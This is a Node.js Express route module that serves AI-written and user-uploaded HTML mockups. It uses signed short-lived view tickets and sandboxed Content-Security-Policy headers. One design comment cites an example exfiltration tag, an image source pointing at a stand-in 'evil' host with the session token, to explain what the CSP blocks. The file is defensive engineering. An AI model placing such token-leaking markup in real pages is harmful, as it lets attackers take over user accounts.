/**
 * The Camada 0 loop, and the one place agent-written HTML is served to a browser.
 *
 * These routes also give `mockups.read` and `mockups.write` — advertised to every agent
 * in `agent-tools.js` since before anything implemented them — something real behind the
 * name.
 */
const aiRuns = require('./ai-runs');
const workspaceIo = require('./workspace-io');
const crypto = require('crypto');
const mockupSessions = require('./mockup-sessions');
const secretBox = require('./secret-box');
const nova = require('./nova');

/**
 * A browser cannot put an Authorization header on an `<iframe src>`, and this app
 * authenticates with a bearer token in localStorage rather than a cookie. So the render
 * URL carries its own short-lived, narrowly-scoped permission instead.
 *
 * The ticket grants exactly one thing — view this one iteration of this one mockup, for
 * the next minute. It is not a session, it cannot be replayed against any other URL, and
 * it exposes nothing about the person who asked for it. That is the whole reason it is
 * acceptable in a query string when a session token would not be.
 */
const TICKET_TTL_MS = 60 * 1000;

function ticketPayload(projectId, sessionId, iterationId, expiresAt) {
  return `${projectId}:${sessionId}:${iterationId}:${expiresAt}`;
}

function signTicket(dataDir, projectId, sessionId, iterationId, now = Date.now()) {
  const expiresAt = now + TICKET_TTL_MS;
  const signature = crypto
    .createHmac('sha256', secretBox.signingKey(dataDir))
    .update(ticketPayload(projectId, sessionId, iterationId, expiresAt))
    .digest('base64url');
  return `${expiresAt}.${signature}`;
}

function ticketValid(dataDir, projectId, sessionId, iterationId, ticket, now = Date.now()) {
  const [rawExpiry, signature] = String(ticket || '').split('.');
  const expiresAt = Number(rawExpiry);
  if (!Number.isFinite(expiresAt) || expiresAt < now || !signature) return false;
  const expected = crypto
    .createHmac('sha256', secretBox.signingKey(dataDir))
    .update(ticketPayload(projectId, sessionId, iterationId, expiresAt))
    .digest('base64url');
  const given = Buffer.from(signature);
  const want = Buffer.from(expected);
  return given.length === want.length && crypto.timingSafeEqual(given, want);
}

/**
 * The headers that make serving agent-written HTML safe.
 *
 * This matters more here than it looks. The session token lives in `localStorage`, the
 * app sets no CSP of its own, and the HTML below was written by a model steered by a
 * client-supplied sentence. Served naively into a same-origin frame, a mockup could read
 * that token and post it anywhere — account takeover through the product's front door.
 *
 *  - `sandbox` as a **CSP directive**, with no `allow-*` tokens, puts the document in an
 *    opaque origin: no localStorage, no window.parent, no cookies. Unlike the iframe
 *    attribute it still applies when someone opens the URL in a tab of its own, which
 *    someone eventually will.
 *  - `default-src 'none'` with no `script-src` blocks script execution *and* every
 *    outbound request, which closes the `<img src="https://evil/?token=">` channel too.
 *    A Camada 0 mockup is specified as one screen with no logic and no real data, so
 *    this enforces the spec rather than fighting it. Never add `allow-scripts`
 *    here. A page that a person brought ready made has headers of its own, below.
 *  - The HTML is deliberately **not sanitised**. Sanitising adversarial markup is an
 *    arms race; the sandbox is the boundary, and a sanitiser here would only buy
 *    confidence that is not earned.
 */
const RENDER_HEADERS = {
  'Content-Type': 'text/html; charset=utf-8',
  'X-Content-Type-Options': 'nosniff',
  'Cache-Control': 'no-store',
  'Content-Security-Policy': [
    'sandbox',
    "default-src 'none'",
    "style-src 'unsafe-inline'",
    'img-src data:',
    'font-src data:',
    "form-action 'none'",
    "base-uri 'none'",
    "frame-ancestors 'self'",
  ].join('; '),
};

/**
 * A page that a person made elsewhere and brought here is shown working, with its own scripts: a screen that one can use
 * is the reason to bring it. It still has nothing of this platform. The origin is opaque, so there is no session token to
 * read and no parent to reach; and nothing leaves, because it can ask for nothing outside itself. What the AI draws never
 * gets these headers.
 */
const RENDER_TRAZIDO = {
  ...RENDER_HEADERS,
  'Referrer-Policy': 'no-referrer',
  'Content-Security-Policy': [
    'sandbox allow-scripts allow-forms allow-modals',
    "default-src 'none'",
    "script-src 'unsafe-inline'",
    "style-src 'unsafe-inline'",
    'img-src data: blob:',
    'font-src data:',
    'media-src data: blob:',
    "connect-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
    "frame-ancestors 'self'",
  ].join('; '),
};

/** What came in the file: the page as it is, or why it cannot be shown. `fora`: it asks for things outside itself, which do not open here. */
function lerTrazido(ficheiro) {
  if (!ficheiro?.buffer?.length) throw new Error('Escolha o ficheiro do ecrã.');
  const html = ficheiro.buffer.toString('utf8').replace(/^\uFEFF/, '');
  if (html.includes('\0') || !/<(!doctype html|html|body|head)\b/i.test(html.slice(0, 20000))) throw new Error('Isto não é uma página HTML. Traga o ecrã num ficheiro .html.');
  const marcas = html.replace(/(<script\b[^>]*>)[\s\S]*?<\/script>/gi, '$1');
  const fora = /<(?:script|img|source|video|audio|iframe)\b[^>]*\ssrc\s*=\s*["']?(?!data:|blob:|#)[^"'\s>]/i.test(marcas) || /<link\b(?=[^>]*rel\s*=\s*["']?stylesheet)[^>]*\shref\s*=\s*["']?(?!data:)[^"'\s>]/i.test(marcas);
  const titulo = (/<title[^>]*>([^<]{1,200})<\/title>/i.exec(marcas)?.[1] || '').replace(/&amp;/g, '&').trim();
  return { html, fora, titulo };
}

function registerMockupRoutes(app, deps) {
  const {
    authMiddleware,
    loadProjectForUser,
    requireProjectEditor,
    updateStore,
    appendActivity,
    nowIso,
    dataDir,
    readJson,
    writeJson,
    startMockupRun,
    upload,
  } = deps;

  const blobDeps = { dataDir, readJson, writeJson };

  app.get('/api/projects/:projectId/mockups', authMiddleware, loadProjectForUser, async (req, res) => {
    const sessions = mockupSessions.listSessions(req.loadedProject).map(mockupSessions.sessionView);
    return res.json({ sessions });
  });

  app.post('/api/projects/:projectId/mockups', authMiddleware, loadProjectForUser, requireProjectEditor, async (req, res) => {
    try {
      let view = null;
      await updateStore(async (store) => {
        const project = store.projects.find((entry) => entry.id === req.params.projectId);
        if (!project) throw new Error('Projeto nao encontrado.');
        const session = mockupSessions.startSession(project, {
          promptText: req.body?.promptText,
          title: req.body?.title,
          epicId: req.body?.epicId,
          maxIterations: req.body?.maxIterations,
          maxCostUsd: req.body?.maxCostUsd,
          actorUserId: req.auth?.user?.id,
        }, nowIso());
        project.updatedAt = nowIso();
        view = mockupSessions.sessionView(session);
        appendActivity(store, {
          actorUserId: req.auth.user.id,
          projectId: project.id,
          action: 'mockup_session_started',
          details: { sessionId: session.id },
        });
      });
      return res.json({ session: view });
    } catch (error) {
      return res.status(400).json({ message: error.message });
    }
  });

  const receber = (req, res, next) => upload.single('ficheiro')(req, res, (e) => (e ? res.status(400).json({ message: e.code === 'LIMIT_FILE_SIZE' ? 'O ficheiro é grande demais. O limite são 25 MB.' : 'O ficheiro não chegou inteiro. Tente outra vez.' }) : next()));

  /** A screen already made comes in as it is, as a new one or as the next version of one that was brought. No AI. */
  if (upload) app.post('/api/projects/:projectId/mockups/trazer', authMiddleware, loadProjectForUser, requireProjectEditor, receber, async (req, res) => {
    try {
      const { html, fora, titulo } = lerTrazido(req.file);
      const ficheiro = Buffer.from(String(req.file.originalname || ''), 'latin1').toString('utf8').slice(0, 160);
      const ecra = String(req.body?.ecra || '');
      let view = null;
      let iterationId = '';
      await updateStore(async (store) => {
        const project = store.projects.find((entry) => entry.id === req.params.projectId);
        if (!project) throw new Error('Projeto nao encontrado.');
        const agora = nowIso();
        let session = ecra ? mockupSessions.findSession(project, ecra) : null;
        if (ecra && !session) throw new Error('Este ecrã já não existe.');
        if (!session) {
          session = mockupSessions.startSession(project, {
            promptText: `Ecrã trazido já feito, do ficheiro ${ficheiro || 'HTML'}.`,
            title: String(req.body?.title || '').trim() || titulo || ficheiro.replace(/\.html?$/i, ''),
            maxIterations: mockupSessions.MAX_TRAZIDAS,
            actorUserId: req.auth?.user?.id,
          }, agora);
        } else if (session.status === 'approved') {
          // Another version of an approved one asks for a new yes.
          mockupSessions.writeSessions(project, mockupSessions.listSessions(project).map((x) => (x.id === session.id ? { ...x, status: 'iterating' } : x)));
        }
        const r = mockupSessions.addIteration(project, session.id, { html, origem: 'trazido', ficheiro, summary: ficheiro }, '', agora);
        iterationId = r.iteration.id;
        project.updatedAt = agora;
        view = mockupSessions.sessionView(r.session);
        appendActivity(store, { actorUserId: req.auth.user.id, projectId: project.id, action: 'mockup_brought', details: { sessionId: session.id, iterationId } });
      });
      await mockupSessions.saveIterationHtml(blobDeps, req.params.projectId, iterationId, html, { trazido: true });
      return res.json({ session: view, aviso: fora ? 'O ecrã está aqui. Usa coisas de fora da página, e essas aqui não abrem: junte tudo no mesmo ficheiro.' : 'O ecrã está aqui, como o fez.' });
    } catch (error) {
      return res.status(400).json({ message: error.message });
    }
  });

  /**
   * When this is the next version of a screen that exists: what the code of that screen says today, for the drawing to
   * start from it. Its page and its styles, up to what a model reads with care.
   */
  async function ecraDeHoje(project, sessionId) {
    const n = nova.ler(project);
    const id = n.ecras[sessionId]?.codigo;
    const e = id && Object.values(n.codigos).flatMap((c) => c.ecras).find((x) => x.id === id);
    if (!e?.cod?.fic || e.cod.saiu) return null;
    const repository = workspaceIo.repositoryOf(project);
    const ler = (f) => workspaceIo.readFile(dataDir, repository, f).catch(() => '');
    const codigo = String(await ler(e.cod.fic) || '');
    if (!codigo.trim()) return null;
    const pasta = e.cod.fic.split('/').slice(0, -1).join('/');
    const estilos = [];
    for (const m of [...codigo.matchAll(/(?:href|from|import)\s*=?\s*\(?["']([^"']+\.css)[^"']*["']/gi)].slice(0, 3)) {
      const f = m[1].startsWith('/') ? m[1].slice(1) : require('path').posix.normalize(`${pasta}/${m[1]}`);
      if (!f.startsWith('..')) estilos.push(String(await ler(f) || ''));
    }
    return { nome: e.nome, faz: e.faz, mostra: e.mostra, accoes: e.accoes, ficheiro: e.cod.fic, codigo: codigo.slice(0, 26000), estilos: estilos.join('\n').slice(0, 14000) };
  }

  /**
   * One turn of the loop.
   *
   * Dispatched directly rather than through the Execução driver: `decideNext` never sees
   * this, no persona history is written, and no stage fingerprint moves — so iterating
   * here cannot make a running Execução go stale.
   */
  app.post('/api/projects/:projectId/mockups/:sessionId/iterate', authMiddleware, loadProjectForUser, requireProjectEditor, async (req, res) => {
    try {
      const project = req.loadedProject;
      const session = mockupSessions.findSession(project, req.params.sessionId);
      const blocked = mockupSessions.blockedReason(session);
      if (blocked) return res.status(409).json({ message: blocked });

      if (mockupSessions.foiTrazido(session.iterations.at(-1))) return res.status(409).json({ message: 'Este ecrã veio feito de fora. Mude-o onde o fez, e traga a versão nova.' });
      const previousId = session.iterations[session.iterations.length - 1]?.id || '';
      // A first turn starts from the mockup the project already has, when it has one:
      // the screen is improved, not reinvented.
      let seededFrom = '';
      let previousHtml = previousId
        ? await mockupSessions.loadIterationHtml(blobDeps, project.id, previousId)
        : '';
      const deHoje = previousId ? null : await ecraDeHoje(project, session.id);
      if (!previousId && !deHoje) {
        const existing = await workspaceIo.readFile(dataDir, workspaceIo.repositoryOf(project), workspaceIo.MOCKUP_ENTRY).catch(() => '');
        if (existing.trim()) { previousHtml = existing; seededFrom = workspaceIo.MOCKUP_ENTRY; }
      }

      const produced = await startMockupRun({
        projectId: project.id,
        session,
        requestText: String(req.body?.requestText || ''),
        previousHtml,
        deHoje,
        motor: typeof req.body?.motor === 'string' ? req.body.motor : null,
        actorUserId: req.auth?.user?.id || '',
      });
      if (produced?.error) return res.status(produced.status || 502).json({ message: produced.error });

      let view = null;
      let iterationId = '';
      await updateStore(async (store) => {
        const target = store.projects.find((entry) => entry.id === req.params.projectId);
        if (!target) throw new Error('Projeto nao encontrado.');
        const result = mockupSessions.addIteration(target, req.params.sessionId, {
          html: produced.html,
          requestText: req.body?.requestText,
          summary: produced.summary,
          costUsd: produced.costUsd,
          llmOptionId: produced.llmOptionId,
        }, previousHtml, nowIso());
        iterationId = result.iteration.id;
        target.updatedAt = nowIso();
        view = mockupSessions.sessionView(result.session);
        appendActivity(store, {
          actorUserId: req.auth.user.id,
          projectId: target.id,
          action: 'mockup_iterated',
          details: {
            sessionId: req.params.sessionId,
            iterationId,
            changedLines: result.iteration.changedLines,
            costUsd: result.iteration.costUsd,
          },
        });
      });

      // The body is written only once the record that points at it exists, so a failed
      // write cannot leave an iteration referring to nothing.
      await mockupSessions.saveIterationHtml(blobDeps, req.params.projectId, iterationId, produced.html);
      await aiRuns.recordAiRun({ updateStore, appendActivity }, req.params.projectId, req.auth.user.id, {
        title: 'Mockup da intenção',
        request: String(req.body?.requestText || session.promptText || '').slice(0, 1000),
        outcome: { costUsd: produced.costUsd, model: produced.llmOptionId, summary: `Ecrã gerado (iteração ${iterationId}).` },
      });
      return res.json({ session: view, seededFrom });
    } catch (error) {
      return res.status(400).json({ message: error.message });
    }
  });

  /**
   * Aprovar / Pedir alteração / Descartar.
   *
   * Approval is the only verdict that writes into project state, which is correct: it
   * is the `ux_mockup → ux_mockup_approved` transform the build policy already declares,
   * and it is the one moment the discovery fingerprint should move.
   */
  app.post('/api/projects/:projectId/mockups/:sessionId/verdict', authMiddleware, loadProjectForUser, requireProjectEditor, async (req, res) => {
    try {
      const verdict = String(req.body?.verdict || '');
      let view = null;
      let promoted = null;
      let approvedId = '';
      await updateStore(async (store) => {
        const project = store.projects.find((entry) => entry.id === req.params.projectId);
        if (!project) throw new Error('Projeto nao encontrado.');
        const session = mockupSessions.recordVerdict(
          project, req.params.sessionId, req.body?.iterationId, verdict, nowIso(),
        );
        approvedId = session.approvedIterationId || '';
        if (verdict === 'approved') {
          promoted = {
            id: `diag_${session.approvedIterationId}`,
            kind: 'mockup',
            title: session.title || 'Mockup aprovado',
            mockupSessionId: session.id,
            mockupIterationId: session.approvedIterationId,
            deliveryStageId: 'discovery',
            createdAt: nowIso(),
          };
          project.diagramArtifacts = [...(project.diagramArtifacts || []), promoted];
        }
        project.updatedAt = nowIso();
        view = mockupSessions.sessionView(session);
        appendActivity(store, {
          actorUserId: req.auth.user.id,
          projectId: project.id,
          action: `mockup_${verdict}`,
          details: { sessionId: req.params.sessionId, iterationId: req.body?.iterationId },
        });
      });
      // An approved screen is the project's mockup: it goes to yourlab/mockup/, where
      // Artefactos shows it and the next Intenção starts from it.
      let writtenTo = '';
      if (verdict === 'approved') {
        const repository = workspaceIo.repositoryOf(req.loadedProject);
        if (repository) {
          const html = await mockupSessions.loadIterationHtml(blobDeps, req.params.projectId, approvedId);
          if (html) {
            const ha = async (file) => Boolean((await workspaceIo.readFile(dataDir, repository, file).catch(() => '')).trim());
            const destino = await mockupSessions.approvedFile(view, workspaceIo.MOCKUP_ENTRY, ha);
            await workspaceIo.writeFiles(dataDir, repository, [{ path: destino, content: html }], `ecrã aprovado: ${view.title || 'sem nome'}`.slice(0, 120));
            await updateStore(async (store) => { const alvo = store.projects.find((entry) => entry.id === req.params.projectId); mockupSessions.writeSessions(alvo, mockupSessions.listSessions(alvo).map((x) => (x.id === view.id ? { ...x, approvedPath: destino } : x))); });
            view = { ...view, approvedPath: destino };
            await workspaceIo.syncProject({ dataDir, updateStore, appendActivity }, req.params.projectId, repository, req.auth.user.id, () => ({
              action: 'workspace_file_saved',
              details: { path: destino, source: 'mockup_approved' },
            }));
            writtenTo = destino;
          }
        }
      }
      return res.json({ session: view, promoted, writtenTo });
    } catch (error) {
      return res.status(400).json({ message: error.message });
    }
  });

  /** A one-minute permission to view one mockup, for the iframe that cannot send a header. */
  app.post('/api/projects/:projectId/mockups/:sessionId/:iterationId/ticket', authMiddleware, loadProjectForUser, async (req, res) => {
    const session = mockupSessions.findSession(req.loadedProject, req.params.sessionId);
    if (!session?.iterations.some((entry) => entry.id === req.params.iterationId)) {
      return res.status(404).json({ message: 'Este mockup já não existe.' });
    }
    return res.json({
      ticket: signTicket(dataDir, req.params.projectId, req.params.sessionId, req.params.iterationId),
      expiresInMs: TICKET_TTL_MS,
    });
  });

  /**
   * The rendered mockup. Read the header block at the top of this file before changing
   * anything here.
   *
   * Authenticated by ticket rather than by the usual middleware, because the caller is
   * an iframe. The ticket is checked before anything is read from disk.
   */
  app.get('/api/projects/:projectId/mockups/:sessionId/:iterationId/render', async (req, res) => {
    res.set(RENDER_HEADERS);
    const { projectId, sessionId, iterationId } = req.params;
    if (!ticketValid(dataDir, projectId, sessionId, iterationId, req.query?.t)) {
      return res.status(403).send('<!doctype html><meta charset="utf-8"><p>Esta ligação expirou. Volte a abrir o mockup.</p>');
    }
    const { html, trazido } = await mockupSessions.loadIteration(blobDeps, projectId, iterationId);
    if (trazido) res.set(RENDER_TRAZIDO);
    return res.send(html || '<!doctype html><meta charset="utf-8"><p>Mockup vazio.</p>');
  });
}

module.exports = { registerMockupRoutes, lerTrazido, RENDER_HEADERS, RENDER_TRAZIDO, signTicket, ticketValid, TICKET_TTL_MS };
